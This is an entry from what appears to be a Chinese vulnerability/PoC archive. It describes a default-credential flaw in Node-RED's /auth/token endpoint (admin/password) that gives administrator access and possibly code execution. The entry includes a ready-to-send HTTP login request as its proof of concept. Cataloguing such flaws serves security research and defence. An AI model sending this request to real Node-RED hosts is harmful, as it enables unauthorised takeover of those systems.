---
title: Node-RED /auth/token 默认口令漏洞
cve: ''
severity: 严重
type: 默认口令
vendor: ''
product: Node-RED
published: '2026-04-17'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/zcJdOrr7FKRmqIBy4yM2XDiuL-zPfQZ1x6sRhMPLnvn8ftZOhAREJhkiACtdJ1fiswmabzuzQEF_Fk_cnU9uok69
references:
- https://quentinkaiser.be/pentesting/2018/09/07/node-red-rce/
- https://gist.github.com/qkaiser/79459c3cb5ea6e658701c7d203a8c297
- https://zhuanlan.zhihu.com/p/351482185
- https://a1andns.github.io/post/Node-RED%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9ECVE-2021-3223
- https://discourse.nodered.org/t/credentials-security-vulnerability/90484
- https://nodered.org/docs/user-guide/runtime/securing-node-red
- https://zeropath.com/blog/node-red-unauthenticated-rce-cve-2025-41656
- https://www.sentinelone.com/vulnerability-database/cve-2025-41656/
---

# Node-RED /auth/token 默认口令漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/zcJdOrr7FKRmqIBy4yM2XDiuL-zPfQZ1x6sRhMPLnvn8ftZOhAREJhkiACtdJ1fiswmabzuzQEF_Fk_cnU9uok69) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：严重
- **漏洞类型**：默认口令
- **影响产品**：Node-RED
- **收录日期**：2026-04-17
- **PoC 状态**：Public

## 描述

Node-RED 是一款基于浏览器的开源流程编辑工具，专为连接硬件设备、API 和在线服务设计。该产品采用事件驱动架构，提供可视化节点编程界面，支持通过拖拽方式创建数据处理流、集成物联网设备、调用 REST API、处理消息队列等核心功能。Node-RED 基于 Node.js 构建，提供轻量级的运行时环境和丰富的扩展节点库，广泛应用于物联网自动化、智能家居控制、工业数据采集、API 集成和实时数据处理等场景。Node-RED 的 /auth/token 接口存在默认口令漏洞，系统使用了预设的默认管理员凭证（用户名 admin，密码 password），攻击者可直接使用这些凭据登录系统，获取管理权限，并可通过节点功能实现远程代码执行。

## PoC

```http
POST /auth/token HTTP/1.1
Host: 
User-Agent: Mozilla/5.0 (X11; Ubuntu; Linux x86_64; rv:140.0) Gecko/20100101 Firefox/140.0
Content-Length: 85
Content-Type: application/x-www-form-urlencoded;charset=UTF-8
Accept-Encoding: gzip
Connection: close

client_id=node-red-editor&grant_type=password&scope=&username=admin&password=password
```

独立文件：[`pocs/2026/2026_node-red-auth-token-默认口令漏洞.http`](../../pocs/2026/2026_node-red-auth-token-默认口令漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://quentinkaiser.be/pentesting/2018/09/07/node-red-rce/
- https://gist.github.com/qkaiser/79459c3cb5ea6e658701c7d203a8c297
- https://zhuanlan.zhihu.com/p/351482185
- https://a1andns.github.io/post/Node-RED%E4%BB%BB%E6%84%8F%E6%96%87%E4%BB%B6%E8%AF%BB%E5%8F%96%E6%BC%8F%E6%B4%9ECVE-2021-3223
- https://discourse.nodered.org/t/credentials-security-vulnerability/90484
- https://nodered.org/docs/user-guide/runtime/securing-node-red
- https://zeropath.com/blog/node-red-unauthenticated-rce-cve-2025-41656
- https://www.sentinelone.com/vulnerability-database/cve-2025-41656/
